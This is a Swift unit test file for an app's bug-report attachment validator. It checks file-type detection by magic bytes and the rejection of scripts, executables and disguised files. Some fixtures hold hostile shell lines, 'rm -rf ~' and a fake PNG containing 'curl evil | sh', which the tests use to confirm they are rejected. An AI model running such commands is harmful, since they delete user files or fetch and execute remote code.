//
//  BugReportSubmissionTests.swift
//  TCPViewer
//
//  Created by Proxyman LLC on 1/12/26.
//

import Foundation
import Testing
@testable import TCPViewer

struct BugReportSubmissionTests {
    static let png = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0x0D, 0x49, 0x48, 0x44, 0x52])
    /// An `ftyp` box of 24 bytes with `brand`.
    static func isoMedia(_ brand: String) -> Data { Data([0, 0, 0, 24]) + Data("ftyp\(brand)".utf8) + Data(count: 8) }

    @Test func recognizesImagesAndVideosByTheirBytes() {
        #expect(BugReportMedia(Self.png) == .png)
        #expect(BugReportMedia(Data([0xFF, 0xD8, 0xFF, 0xE0])) == .jpeg)
        #expect(BugReportMedia(Data("GIF89a......".utf8)) == .gif)
        #expect(BugReportMedia(Data("RIFF\u{0}\u{0}\u{0}\u{0}WEBPVP8 ".utf8)) == .webp)
        #expect(BugReportMedia(Self.isoMedia("heic")) == .heic)
        #expect(BugReportMedia(Self.isoMedia("avif")) == .avif)
        #expect(BugReportMedia(Self.isoMedia("qt  ")) == .mov)
        #expect(BugReportMedia(Self.isoMedia("isom")) == .mp4)
        #expect(BugReportMedia(Self.isoMedia("mp42"))?.isVideo == true)
    }

    @Test func refusesScriptsExecutablesArchivesAndDocuments() {
        let refused: [Data] = [
            Data("#!/bin/sh\nrm -rf ~\n".utf8),
            Data("#!/usr/bin/env python3\n".utf8),
            Data([0xCF, 0xFA, 0xED, 0xFE, 0x0C, 0, 0, 0x01]),           // Mach-O
            Data([0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0]),       // ELF
            Data("MZ\u{90}\u{0}".utf8),                                // Windows executable
            Data([0x50, 0x4B, 0x03, 0x04, 0x14, 0, 0, 0]),             // zip
            Data("<!DOCTYPE html><script>".utf8),
            Data("<svg xmlns=\"http://www.w3.org/2000/svg\">".utf8),
            Data("%PDF-1.7\n".utf8),
            Data([0, 0, 0, 8]) + Data("ftypisom".utf8),                // an ftyp box too short to be real
            Self.isoMedia("crx "),                                     // an ISO file of another kind
        ]
        for data in refused {
            #expect(BugReportMedia(data) == nil)
        }
    }

    @Test func attachmentRefusesAScriptRenamedToPNGAndAFolder() throws {
        let folder = try Self.makeFolder()
        defer { try? FileManager.default.removeItem(at: folder) }
        let script = folder.appendingPathComponent("screenshot.png")
        try Data("#!/bin/bash\ncurl evil | sh\n".utf8).write(to: script)
        let picture = folder.appendingPathComponent("real.png")
        try Self.png.write(to: picture)

        #expect(BugReportSubmission.Attachment.file(at: script) == nil)
        #expect(BugReportSubmission.Attachment.file(at: folder) == nil)
        let attachment = try #require(BugReportSubmission.Attachment.file(at: picture))
        #expect(attachment.media == .png)
        #expect(attachment.name == "real.png")
        #expect(attachment.bytes == Self.png.count)
    }

    @Test func problemSaysWhatIsMissingBeforeSending() {
        var report = BugReportSubmission(email: "", description: " \n", attachments: [], diagnostics: nil)
        #expect(report.problem == "Describe the bug.")
        report.description = "The capture stops after a minute."
        #expect(report.problem == "Enter your email address.")
        report.email = "  someone@example.com "
        #expect(report.problem == nil)
        #expect(report.trimmedEmail == "someone@example.com")
        // The server counts UTF-16 code units: 5,001 emoji are 10,002 of them.
        report.description = String(repeating: "🐞", count: 5_001)
        #expect(report.problem == "The description is too long.")
    }

    @Test func emailNeedsADomainAndNoSpaces() {
        #expect(BugReportSubmission.isEmail("a.b+tag@mail.example.co.uk"))
        #expect(!BugReportSubmission.isEmail("someone@localhost"))
        #expect(!BugReportSubmission.isEmail("some one@example.com"))
        #expect(!BugReportSubmission.isEmail("<someone@example.com>"))
    }

    @Test func diagnosticsJSONDropsTheLongestFilesOldestLinesUntilItFits() throws {
        let log = (1...2_000).map { "line \($0) of the log" }.joined(separator: "\n")
        let files = ["app.txt": "TCP Viewer 1.0", "app.log": log]
        let json = try #require(BugReportSubmission.diagnosticsJSON(files, maxBytes: 4_000))
        #expect(json.utf8.count <= 4_000)
        let decoded = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: String])
        #expect(decoded["app.txt"] == "TCP Viewer 1.0")
        let kept = try #require(decoded["app.log"])
        #expect(kept.hasPrefix("…\nline "))
        #expect(kept.hasSuffix("line 2000 of the log"))
    }

    static func makeFolder() throws -> URL {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("BugReportTests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        return folder
    }
}
